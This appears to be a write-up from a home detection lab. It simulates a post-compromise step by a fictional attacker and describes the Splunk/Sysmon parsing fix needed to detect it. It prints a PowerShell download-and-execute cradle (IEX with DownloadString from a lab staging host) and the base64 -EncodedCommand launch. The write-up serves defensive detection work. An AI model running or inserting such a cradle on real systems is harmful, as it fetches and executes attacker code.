# Attack 3: Encoded PowerShell execution — T1059.001

**Who:** DarkAxle, past the initial foothold. A compromised user runs an obfuscated PowerShell
one-liner to pull down and execute a second-stage script from infrastructure they control. Base64
encoding (`-EncodedCommand`) isn't privilege escalation or exploitation — it's just trying to keep
the command off a quick glance at process history or a naive string-match block.

**From:** WM-WS01 itself (simulating a user-context compromise, not a remote attack like 1 and 2).
**Target of the command:** `http://10.10.10.66:8080/stage2.ps1` — WM-KALI standing in for DarkAxle's
staging server. No listener was running, so the download fails; the point is catching the attempt,
not the payload.

## The command

```powershell
IEX (New-Object Net.WebClient).DownloadString('http://10.10.10.66:8080/stage2.ps1')
```
base64'd (UTF-16LE, what `-EncodedCommand` expects) and run as:
```
powershell.exe -NoProfile -EncodedCommand SQBFAFgA...
```

## Result

The download failed ("Unable to connect to the remote server") exactly as expected — nothing is
listening on Kali. That's fine. The thing worth detecting already happened the moment
`powershell.exe` launched with `-EncodedCommand`: an analyst doesn't need the callback to succeed to
know someone tried to stage something.

## A real infrastructure gap found while building this one

Sysmon's logs were landing in Splunk as **completely unparsed raw XML** — no `EventID`, `Image`, or
`CommandLine` fields at all. The Windows Security log's fields worked fine without installing the
Splunk Add-on for Sysmon (which Phase 1 skipped on purpose), so it looked like that skip was free.
It wasn't: Sysmon uses a different, XML-rendered sourcetype that Splunk's built-in parsing doesn't
touch. Fixed with a hand-written `props.conf` (`configs/splunk/apps/wm_siem_base/local/props.conf`)
extracting the fields this repo's Sigma rules actually need, as config — not by clicking "install"
on a Splunkbase app. Full story, including a second bug in getting that config to apply at all,
is in [the disposition](../../evidence/powershell_encoded_command/disposition.md).

## Why this attack third

Rounds out the identity-and-execution picture: 1 and 2 were pre-compromise (getting in), this one is
post-compromise (what you do once you're in). Matches the DarkAxle narrative moving from recon to
staging.
